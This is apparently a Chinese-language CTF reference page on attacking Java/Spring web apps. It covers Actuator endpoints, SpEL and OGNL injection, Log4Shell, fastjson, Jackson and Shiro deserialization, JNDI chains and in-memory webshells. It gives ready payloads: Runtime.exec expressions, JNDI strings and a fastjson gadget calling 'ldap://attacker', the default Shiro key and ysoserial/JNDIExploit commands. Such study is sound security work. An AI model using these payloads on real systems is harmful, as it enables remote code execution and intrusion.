---
title: CTF Web - Java/Spring 表达式与反序列化
categories: ["web"]
topics:
  - Spring Boot
  - SpEL
  - OGNL
  - log4j2
  - fastjson
  - Jackson
  - Shiro
  - JNDI
  - 内存马
signals:
  - spring
  - actuator
  - spel
  - ognl
  - log4j
  - fastjson
  - jackson
  - shiro
  - rememberMe
load_when: 题目是 Spring Boot/Java Web、有 Actuator/SpEL/OGNL 参数、Cookie 有 rememberMe、JSON 反序列化或日志注入，需要 RCE/读文件。
---

# CTF Web - Java/Spring 表达式与反序列化

> **适用版本**: Spring Boot 2.7–3.3，Spring Framework 5.3–6.1，log4j2 2.14–2.17，fastjson 1.2.x，Shiro 1.2–1.13，JDK 8–17
> **最后更新**: 2026-11-28
> **覆盖**: Actuator、SpEL/OGNL 注入、log4shell、fastjson/Jackson、Shiro、JNDI 利用、内存马
> **参考**: Spring 文档, log4j 安全页, fastjson, Shiro, ysoserial, JNDIExploit

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [Spring Boot 与 Actuator](#spring-boot-与-actuator)
  - [SpEL 注入](#spel-注入)
  - [OGNL 与 Struts2](#ognl-与-struts2)
  - [log4j2 JNDI](#log4j2-jndi)
  - [fastjson 反序列化](#fastjson-反序列化)
  - [Jackson 与 Shiro](#jackson-与-shiro)
  - [JNDI 利用与 JDK 限制](#jndi-利用与-jdk-限制)
  - [内存马](#内存马)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

Java 题的“RCE 面”比 PHP 窄但更“结构化”：表达式注入、反序列化、JNDI、Actuator。先指纹识别框架与版本，再选链。

五分钟内做完：

1. 看响应头/报错：`Whitelabel Error Page`、`X-Application-Context` → Spring Boot。
2. 试 `/actuator`、`/actuator/env`、`/actuator/heapdump`、`/env`、`/jolokia`。
3. 找参数注入点：`?name=`、模板、排序字段、`message`、`callback`。
4. 看 Cookie：`rememberMe=` → Shiro；看 JSON 接口是否 fastjson。
5. 看日志注入：UA/参数进入 log4j2（Log4Shell）。

| 现象 | 推断 | 下一步 |
|---|---|---|
| Whitelabel 页面 | Spring Boot | 爆破 Actuator |
| `/actuator/env` 可访问 | 配置泄露 | 读 `spring.datasource`/密钥 |
| `rememberMe` Cookie | Shiro | 找 key，ysoserial |
| JSON 报 `autoType` | fastjson | 构造 `@type` |
| 参数被拼进 `SpelExpressionParser` | SpEL 注入 | `T(java.lang.Runtime)` |
| 日志里有 `${jndi:...}` | log4shell | 起 LDAP 服务 |
| Struts2 的 `.action` | OGNL | S2-xxx payload |

## 核心知识点

### Spring Boot 与 Actuator

Actuator 暴露运维端点，常见高危：

| 端点 | 风险 |
|---|---|
| `/actuator/env` | 读环境变量、改配置（`POST`） |
| `/actuator/heapdump` | 下载堆 dump，找密码/密钥 |
| `/actuator/jolokia` | JMX 操作，可 RCE |
| `/actuator/gateway/routes` | Spring Cloud Gateway SpEL RCE |
| `/actuator/loggers` | 改日志级别 |
| `/actuator/mappings` | 看全部路由 |

利用：

- `/env` 改 `spring.cloud.gateway.routes[0].uri` + `filters` 注入 SpEL；
- `/heapdump` 用 `jvisualvm`/`MAT` 打开，搜 `password`/`flag`；
- `/jolokia` 调 `logback` 的 `reloadByURL` 加载恶意配置。

### SpEL 注入

Spring Expression Language，常见于 `@Value("#{...}")`、`SpelExpressionParser`、`spring.cloud.gateway`。payload：

```
T(java.lang.Runtime).getRuntime().exec("id")
new java.lang.ProcessBuilder("id").start()
T(org.springframework.util.StreamUtils).copy(T(java.lang.Runtime).getRuntime().exec("cat /flag").getInputStream(), T(java.lang.System).out)
```

回显：把命令输出写进 response（`StreamUtils.copy`）或写文件到静态目录。

### OGNL 与 Struts2

Struts2 的 OGNL 注入历史漏洞多（S2-045/046/016/032/057）。识别 `.action`/`.do` 后缀与 `Content-Type` 报错。payload 形如：

```
%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...
```

CTF 里通常给一个已知 CVE，直接用公开 payload 打。

### log4j2 JNDI

Log4Shell（CVE-2021-44228）：`${jndi:ldap://attacker/a}`。触发点：任何被 log 的字符串（UA、参数、用户名）。

利用链：

1. 起 LDAP/RMI 服务（`JNDIExploit`/`marshalsec`）；
2. 目标 JNDI 拉取恶意 class；
3. class 静态初始化执行命令。

JDK 限制：

- JDK 8u191+ 默认 `com.sun.jndi.ldap.object.trustURLCodebase=false`，远程 class 加载受限；
- 需要本地 gadget（`Tomcat`/`Groovy`/`BeanFactory`）做二次利用；
- JDK 17+ 更强限制，需 `trustSerialData` 或本地链。

### fastjson 反序列化

fastjson 的 `@type` 自动类型：

```json
{"@type":"java.lang.AutoCloseable","@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",...}
```

利用需要 `TemplatesImpl` + `_bytecodes`（恶意 class）。新版本有 `safeMode`、`autoTypeSupport` 黑名单；绕过靠新 gadget（`JdbcRowSetImpl` + JNDI、`BadAttributeValueExpException`、`MiscCodec`）。

CTF 里识别：JSON 接口 + 报错含 `fastjson`；用 `dnslog` 验证 JNDI 出网。

### Jackson 与 Shiro

**Jackson**：默认不开启多态，但 `enableDefaultTyping`/`@JsonTypeInfo` 时可用 `["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://..."}]` 触发 JNDI。

**Shiro**：`rememberMe` Cookie 是 AES 加密的序列化数据，key 硬编码（`kPH+bIxk5D2deZiIxcaaaA==` 等）。流程：

1. 用 key 解 Base64 + AES 解密，确认结构；
2. `ysoserial` 生成 CommonsBeanutils/CommonsCollections gadget；
3. AES 加密 + Base64，作为 `rememberMe` 发送。

工具 `shiro_attack`/`ShiroExploit` 可自动爆破 key 与链。

### JNDI 利用与 JDK 限制

JNDI 是“名字服务”，`lookup(url)` 可加载远程对象。利用：

- **RMI**：`rmi://attacker/Exploit`；
- **LDAP**：`ldap://attacker/Exploit`；
- **本地 gadget**：JDK 高版本不能远程加载 class，改用 LDAP 返回序列化数据 + 本地 `BeanFactory` 链。

`JNDIExploit` 内置多条链与回显，适合 CTF。

### 内存马

拿到一次 RCE 后，常需“持久化访问”或“绕过文件写入限制”。内存马把恶意 Filter/Servlet/Valve 注册进容器：

- Tomcat：`FilterDef`/`Wrapper` 动态注册；
- Spring：`RequestMappingHandlerMapping` 注册 Controller；
- Agent 型：`Instrumentation` 改写字节码。

CTF 里较少考“持久化”，更多是“无文件回显”：把命令执行结果直接写 response。

## 攻击链与解题流程

### Step 1：指纹

响应头、报错页、`/actuator`、Cookie、静态资源路径。确认 Spring/Shiro/fastjson/Struts2 与版本。

### Step 2：找入口

Actuator 未授权 → 直接利用；参数进表达式 → SpEL/OGNL；JSON → fastjson；Cookie → Shiro；日志 → log4shell。

### Step 3：验证出网

用 `dnslog`/`ceye` 验证 JNDI/URL 加载；无外网则用本地回显/写文件。

### Step 4：构造链

ysoserial/JNDIExploit/公开 payload；按 JDK 版本选链。

### Step 5：回显与读 flag

`StreamUtils.copy` 回显、写静态文件、反连 shell、读 `/flag`。

### Step 6：验证

本地复现环境（同版本）先打通，再打远程。

## 常见变体与绕过

- **Actuator 路径前缀**：`/manage/actuator`、`/api/actuator`。
- **SpEL 过滤**：`T(` 被禁时用 `new`/反射/`ScriptEngine`。
- **fastjson safeMode**：找新 gadget 或 `autoType` 绕过。
- **Shiro key 更换**：爆破常见 key 列表。
- **JDK 17 限制**：本地 gadget + 反序列化。
- **WAF**：分块/编码/大小写。

## 工具与脚本模板

```bash
# 1. Actuator 探测
for p in /actuator /actuator/env /actuator/heapdump /actuator/jolokia /env /jolokia; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "http://target$p"
done

# 2. Shiro key 检测
python3 shiro_attack.py -u http://target -k kPH+bIxk5D2deZiIxcaaaA==

# 3. ysoserial
java -jar ysoserial.jar CommonsBeanutils1 'id' | base64 -w0

# 4. JNDIExploit
java -jar JNDIExploit.jar -i attacker-ip
```

```java
// 5. SpEL 回显
T(org.springframework.util.StreamUtils).copy(
  T(java.lang.Runtime).getRuntime().exec(new String[]{"sh","-c","cat /flag"}).getInputStream(),
  T(java.lang.System).out)
```

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/x","autoCommit":true}
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| Actuator 404 | 路径前缀/未暴露 | 爆破常见前缀 |
| SpEL 无回显 | 输出没写回 | 用 StreamUtils/写文件 |
| JNDI 不连 | 无外网/JDK 限制 | 用 dnslog 先验证 |
| fastjson 报错 | 版本 safeMode | 换 gadget |
| Shiro 解密失败 | key 不对 | 爆破 key 列表 |
| 内存马无效 | 容器版本差异 | 用对应容器实现 |

验证：每步单独确认（出网、执行、回显），再串起来。

## 进阶方向

- Spring Cloud Gateway/Function 的 SpEL 新 CVE。
- fastjson 1.2.83+ 的绕过。
- JDK 17/21 下的 JNDI 本地 gadget。
- Tomcat/Spring 内存马免杀。
- 与反序列化链组合（`knowledge/web-deserialization.md`）。

## 参考来源

- [Spring Boot Actuator](https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html) — 访问于 2026-11-28
- [log4j 安全页](https://logging.apache.org/log4j/2.x/security.html) — 访问于 2026-11-28
- [fastjson](https://github.com/alibaba/fastjson) — 访问于 2026-11-28
- [Apache Shiro](https://github.com/apache/shiro) — 访问于 2026-11-28
- [ysoserial](https://github.com/frohoff/ysoserial) — 访问于 2026-11-28
- [JNDI-Injection-Exploit](https://github.com/welk1n/JNDI-Injection-Exploit) — 访问于 2026-11-28
- [PortSwigger 反序列化](https://portswigger.net/web-security/deserialization) — 访问于 2026-11-28
- [Spring Framework](https://spring.io/projects/spring-framework) — 访问于 2026-11-28
